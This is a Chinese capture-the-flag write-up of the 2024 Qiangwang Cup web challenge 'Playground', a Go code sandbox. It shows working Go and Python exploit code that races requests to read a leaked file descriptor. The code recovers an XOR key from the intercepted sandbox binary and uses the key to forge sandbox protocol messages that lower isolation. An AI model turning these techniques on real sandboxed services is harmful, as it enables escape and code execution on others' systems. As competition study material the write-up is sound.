---
赛事: 强网杯（第八届）
年份: 2024
阶段: 初赛（线上赛，2024-11-02 起，赛程 32 小时）
题目: Playground
方向: Web
来源: https://github.com/CTF-Archives/2024-qwbs8, https://blog.s1um4i.com/2024-QWBCTF, https://jaspersec.top/posts/357825894.html
抓取时间: 2026-12-13
完整度: 完整
---

# Playground（Web · 强网杯 2024 初赛）

## 题面

> Go playground designed for newbie

## 分析

题目是个 Go playground：`app.py` 收 `POST /api/run {code}`，把代码丢进 Go sandbox 编译执行并回结果。

核心缺陷：**sandbox 里 close 了一堆 fd，但漏了一条 connection 没 close**。这条 fd 会被继承到 `/prog`（真正被执行的沙箱进程），于是我们的程序可以直接 `recvfrom` 这条 fd，**截获 app.py 下发 prog 的加密数据**。

而 `app.py` 下发的 prog 是 **XOR 一个 key** 的密文，prog 本身已知（就是 sandbox 的 ELF）⇒ 截到密文，与 prog 对应位置逐字节 XOR 就能还原 key。

拿到 key 之后：

- 可以用 key 加密/解密沙箱协议，自由与 sandbox 交互；

- 可以改 options **降低 sandbox level**，`level = 0` 相当于 root RCE（只剩 `chroot` 和几条不痛不痒的 seccomp）。


## 利用步骤

**① 探测 fd**：写一个 Go 程序遍历 fd 0~99 全部 `syscall.Recvfrom`，打印非预期长度的数据。加 `SIGALRM` 1 秒超时防止卡死：

```
package main
import (
 "fmt"
 "os"
 "os/signal"
 "syscall"
)

func main() {
  sigc := make(chan os.Signal, 1)
  signal.Notify(sigc, syscall.SIGALRM)
 go func() { _ = <-sigc; os.Exit(1); }()
  syscall.Syscall(syscall.SYS_ALARM, 1, 0, 0)

  buf := make([]byte, 12345)
 for i := 0; i < 100; i++ {
 for true {
      n, _, err := syscall.Recvfrom(i, buf, 0)
 if err != nil || n == 0 {
 break
      }
 if n != 12345 {
        fmt.Printf("%d: (%d) %x\n", i, n, buf[:n])
      }
    }
  }
}
```


**② 并发打竞争**：app.py 是在父进程里把 prog 写进管道/套接字，多个请求并发才有机会在子进程继承到那条未关闭的 fd 时抢到数据。8 线程并发打：

```
PROG = '< 上面的程序 >'

def work_thread():
 while True:
        j = requests.post('http://XXXXXX:5000/api/run', json={'code': PROG}).json()
 if j['status'] == 'success':
 print(base64.b64decode(j['data']).decode())

for _ in range(8):
    threading.Thread(target=work_thread).start()
```


作者补充：app.py 发数据是按 **0x10000** 分包的，所以截到的不完整数据大概率是 0x10000 边界末尾那段 —— 拿这段与 prog 对应偏移 XOR 即可还原 key。


**③ 与 sandbox 交互**：`net.Dial` 在沙箱里用不了，只能手敲系统调用（`syscall.Socket/SockaddrInet4/Connect/Sendto`）。协议是 `int32 总长 + int32(48) + 0x40 挑战 + 加密后的 ELF`：

```
package main
import (
 "bufio"
 "bytes"
 "encoding/binary"
 "encoding/hex"
 "fmt"
 "os"
 "syscall"
 "unsafe"
)

func main() {
  key, err := hex.DecodeString("<key>")
  exe, err := hex.DecodeString("<prog ELF>")

  socket, err := syscall.Socket(syscall.AF_INET, syscall.SOCK_STREAM, 0)

 var addr syscall.SockaddrInet4
  addr.Port = 2077
  addr.Addr = [4]byte{127, 0, 0, 1}
  err = syscall.Connect(socket, &addr)

  chall := make([]byte, 0x40)
  n, _, err := syscall.Recvfrom(socket, chall, 0)
 for i, b := range key {
    chall[i] ^= b
  }
 for i, _ := range exe {
    exe[i] ^= key[i % len(key)]
  }

 var buf bytes.Buffer
  writer := bufio.NewWriter(&buf)
  binary.Write(writer, binary.LittleEndian, int32(len(exe) + len(chall)))
  binary.Write(writer, binary.LittleEndian, int32(48))
  writer.Write(chall)
  writer.Write(exe)
  writer.Flush()
  syscall.Sendto(socket, buf.Bytes(), 0, nil)

  buf2 := make([]byte, 1024)
 for true {
    n, _, err := syscall.Recvfrom(socket, buf2, 0)
 if err != nil || n == 0 {
 break
    }
    fmt.Printf("%x\n", buf2[:n])
  }
}
```


剩余 root escape 部分原作者未展开。


## flag

公开题解未给出 flag 明文（只写到 sandbox 降级为止）。
